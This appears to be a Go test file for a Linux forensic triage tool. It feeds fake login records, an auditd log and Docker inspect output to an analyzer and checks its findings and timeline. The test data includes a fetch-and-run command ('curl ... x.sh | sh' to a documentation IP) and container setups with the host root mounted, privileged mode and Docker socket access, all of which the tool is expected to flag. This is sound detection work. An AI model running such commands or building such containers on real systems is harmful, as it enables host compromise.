package analysis

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const inspecaoDocker = `[
 {"Id":"aaaaaaaaaaaaaaaaaaaaaaaa","Name":"/triagem-lab","Created":"2027-01-10T12:01:00.5Z","Path":"/triagem-lab","Args":[],
  "State":{"Status":"created","StartedAt":"0001-01-01T00:00:00Z"},"Config":{"Image":"triagem-lab:vazia"},
  "HostConfig":{"Privileged":true,"NetworkMode":"default","Binds":["/:/hospedeiro"]},"Mounts":[]},
 {"Id":"bbbbbbbbbbbbbbbbbbbbbbbb","Name":"/agente","Created":"2027-01-09T08:00:00Z","Path":"/bin/agente","Args":["--porta","9100"],
  "State":{"Status":"running","StartedAt":"2027-01-09T08:00:01Z"},"Config":{"Image":"exemplo/agente:1"},
  "HostConfig":{"Privileged":true,"NetworkMode":"host","PidMode":"host"},"Mounts":[{"Type":"bind","Source":"/proc","Destination":"/host/proc"}]},
 {"Id":"cccccccccccccccccccccccc","Name":"/painel","Created":"2027-01-09T09:00:00Z","Path":"/painel","Args":null,
  "State":{"Status":"running","StartedAt":"2027-01-09T09:00:01Z"},"Config":{"Image":"exemplo/painel:2"},
  "HostConfig":{"Privileged":false,"NetworkMode":"bridge"},"Mounts":[{"Type":"bind","Source":"/var/run/docker.sock","Destination":"/var/run/docker.sock"},{"Type":"volume","Source":"/var/lib/docker/volumes/x/_data","Destination":"/dados"}]},
 {"Id":"dddddddddddddddddddddddd","Name":"/web","Created":"2027-01-09T10:00:00Z","Path":"nginx","Args":["-g","daemon off;"],
  "State":{"Status":"running","StartedAt":"2027-01-09T10:00:01Z"},"Config":{"Image":"nginx:1.27"},
  "HostConfig":{"Privileged":false,"NetworkMode":"bridge"},"Mounts":[{"Type":"bind","Source":"/srv/site","Destination":"/usr/share/nginx/html"}]}
]`

func TestSessoesAuditdEDocker(t *testing.T) {
	ad := filepath.Join("..", "artefatos")
	col := coletaFalsa(t, "lnx", map[string]string{
		"arquivos/var/log/wtmp":            lerTeste(t, filepath.Join(ad, "utmp", "testdata", "wtmp")),
		"arquivos/var/log/btmp":            lerTeste(t, filepath.Join(ad, "utmp", "testdata", "btmp")),
		"arquivos/var/log/audit/audit.log": lerTeste(t, filepath.Join(ad, "auditd", "testdata", "exemplo.log")),
		"docker/inspecao.json":             inspecaoDocker,
		"arquivos/bodyfile.txt":            "0|/etc/passwd|1|r/rrw-r--r--|0|0|10|1|1|1|1\n",
	})
	r, err := Analisar(col, Opcoes{}, "teste")
	if err != nil {
		t.Fatal(err)
	}
	l := r.Linux
	if l == nil || l.Logins != 2 || l.LoginsFalhos != 2 || len(l.Execucoes) != 3 || l.EventosAudit != 7 || len(l.Conteineres) != 4 || !l.TemBodyfile {
		t.Fatalf("resumo inesperado: %+v (avisos %v)", l, r.Avisos)
	}
	x := l.Execucoes[0]
	if x.Comando != "bash -c curl http://203.0.113.9/x.sh | sh" || x.AUID != "1000" || x.UID != "0" || x.Pasta != "/home/ana" || x.Programa != "/usr/bin/bash" || x.ChaveRegr != "triagem-lab" {
		t.Errorf("execução auditada: %+v", x)
	}
	regras := map[string]string{}
	for _, a := range r.Achados {
		if strings.HasPrefix(a.Regra, "lnx.auditd.") || strings.HasPrefix(a.Regra, "lnx.docker.") {
			regras[a.Regra+" "+a.Titulo] = a.Severidade.String()
		}
	}
	esperado := map[string]string{
		"lnx.auditd.comando Comando suspeito registrado pelo auditd: bash -c curl http://203.0.113.9/x.sh | sh": "alta",
		"lnx.docker.raiz_montada Contêiner com a raiz da máquina montada: triagem-lab":                          "alta",
		"lnx.docker.privilegiado Contêiner em modo privilegiado: agente":                                        "média",
		"lnx.docker.soquete Contêiner com acesso ao soquete do Docker: painel":                                  "baixa",
	}
	if len(regras) != len(esperado) {
		t.Errorf("achados: %v", regras)
	}
	for k, v := range esperado {
		if regras[k] != v {
			t.Errorf("achado %q: severidade %q; esperado %q", k, regras[k], v)
		}
	}
	var linha []string
	for _, e := range r.Eventos {
		switch e.Fonte {
		case "wtmp", "btmp", "auditd", "docker":
			linha = append(linha, e.Horario.Format("15:04:05")+" "+e.Fonte+" "+e.Tipo)
		}
	}
	for _, quer := range []string{"11:00:00 wtmp inicialização do sistema", "12:00:00 wtmp login", "12:05:00 wtmp login", "12:10:00 btmp login com falha",
		"12:00:00 auditd comando suspeito", "12:00:10 auditd autenticação ou conta", "12:00:21 auditd autenticação ou conta", "12:01:00 docker contêiner criado"} {
		if !strings.Contains("\n"+strings.Join(linha, "\n")+"\n", "\n"+quer+"\n") {
			t.Errorf("linha do tempo sem %q:\n%s", quer, strings.Join(linha, "\n"))
		}
	}
	saida := t.TempDir()
	if _, err := r.Gravar(saida, col); err != nil {
		t.Fatal(err)
	}
	for nome, trecho := range map[string]string{"sessoes.csv": "login com falha,admin,ssh:notty,198.51.100.9,198.51.100.9", "auditd_execucoes.csv": "ls -la /home/ana/x",
		"relatorio.html": "Sessões, auditoria e contêineres"} {
		b, err := os.ReadFile(filepath.Join(saida, nome))
		if err != nil || !strings.Contains(string(b), trecho) {
			t.Errorf("%s sem %q (erro %v)", nome, trecho, err)
		}
	}
}

// Máquina limpa: logins normais, contêiner comum e auditoria sem comandos
// suspeitos não geram achado.
func TestLinuxLimpoSemAchados(t *testing.T) {
	col := coletaFalsa(t, "limpo", map[string]string{
		"arquivos/var/log/wtmp": lerTeste(t, filepath.Join("..", "artefatos", "utmp", "testdata", "wtmp")),
		"arquivos/var/log/audit/audit.log": `type=SYSCALL msg=audit(1799582430.007:105): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=2 auid=1000 uid=1000 tty=pts1 comm="ls" exe="/usr/bin/ls" key=(null)
type=EXECVE msg=audit(1799582430.007:105): argc=2 a0="ls" a1="-la"
`,
		"docker/inspecao.json": `[{"Id":"dd","Name":"/web","Created":"2027-01-09T10:00:00Z","Path":"nginx","Args":[],"State":{"Status":"running"},"Config":{"Image":"nginx:1.27"},"HostConfig":{"Privileged":false},"Mounts":[]}]`,
	})
	r, err := Analisar(col, Opcoes{}, "teste")
	if err != nil {
		t.Fatal(err)
	}
	for _, a := range r.Achados {
		if a.Severidade >= Baixa {
			t.Errorf("achado inesperado em máquina limpa: %s (%s)", a.Titulo, a.Regra)
		}
	}
	if r.Linux == nil || len(r.Linux.Execucoes) != 1 || r.Linux.Execucoes[0].ChaveRegr != "" {
		t.Errorf("artefatos: %+v", r.Linux)
	}
}
